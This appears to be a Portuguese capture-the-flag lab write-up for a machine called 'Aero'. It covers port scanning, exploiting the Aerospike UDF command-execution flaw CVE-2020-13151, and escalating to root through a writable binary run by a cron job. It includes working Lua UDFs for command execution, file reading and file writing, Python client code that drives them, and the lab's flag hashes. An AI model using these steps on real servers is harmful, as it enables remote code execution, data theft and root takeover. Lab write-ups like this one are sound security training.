# Aero — 192.168.131.143

## Nmap

```
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
81/tcp   open  hosts2-ns
443/tcp  open  https
3000/tcp open  ppp
3001/tcp open  nessus
3003/tcp open  cgms        ← Aerospike Database
3306/tcp open  mysql
5432/tcp open  postgresql
```

## Initial Access — CVE-2020-13151 (Aerospike RCE)

Porta 81 → fonte HTML revela `<title>Attendance and Payroll System</title>`.  
Porta 3003 → Aerospike Database 5.1.0.1 → vulnerável ao CVE-2020-13151 (OS Command Execution via UDF).

Exploit: `49067.py` (searchsploit "aerospike"). O check de versão tem bug — corrigir `fixed = [5,1,0,3]` no `_is_vuln()`.

Criar `poc.lua` com `os.execute`:

```lua
function runCMD(rec, cmd)
  os.execute(cmd)
  return "done"
end
```

O serviço roda como usuário `aero` (UID 1000). SSH bloqueado por `DenyUsers aero` no sshd_config.

Exfiltração de dados via Aerospike UDF com io.open (Lua):

```lua
function readFile(rec, path)
  local f = io.open(path, "r")
  if f then
    local content = f:read("*a")
    f:close()
    return content
  end
  return "file_not_found"
end
```

```python
# Registrar UDF e ler arquivo diretamente via cliente Python
import aerospike
client = aerospike.client({'hosts': [('192.168.131.143', 3000)], 'policies': {'timeout': 8000}}).connect()
client.udf_put('read_file.lua')
client.put(('test', 'flags', 'key1'), {'v': 1})
result = client.apply(('test', 'flags', 'key1'), 'read_file', 'readFile', ['/home/aero/local.txt'])
print(result)
```

## local.txt

```
1fbbf2cd9f71b4bb46fb7533fe48a60c
```

## Privilege Escalation — Writeable binary executado por root

Cron job encontrado: `*/1 * * * * root /root/aerospike.sh` → executa `/opt/aerospike/bin/asadm` como root.

`asadm` é propriedade do usuário `aero` → sobrescrever via UDF write_file:

```lua
function writeFile(rec, path, content)
  local f = io.open(path, "w")
  if f then
    f:write(content)
    f:close()
    return "ok"
  end
  return "error"
end
```

```python
payload = '''#!/usr/bin/env python2.7
import shutil, os
shutil.copy("/root/proof.txt", "/var/www/html/proof.txt")
os.chmod("/var/www/html/proof.txt", 0o644)
'''
client.udf_put('write_file.lua')
client.apply(('test', 'flags', 'key5'), 'write_file', 'writeFile', ['/opt/aerospike/bin/asadm', payload])
```

Aguardar até 60s e buscar via HTTP:

```bash
curl http://192.168.131.143/proof.txt
```

## proof.txt

```
50656f47a1da776dbf522d20ecc212b2
```
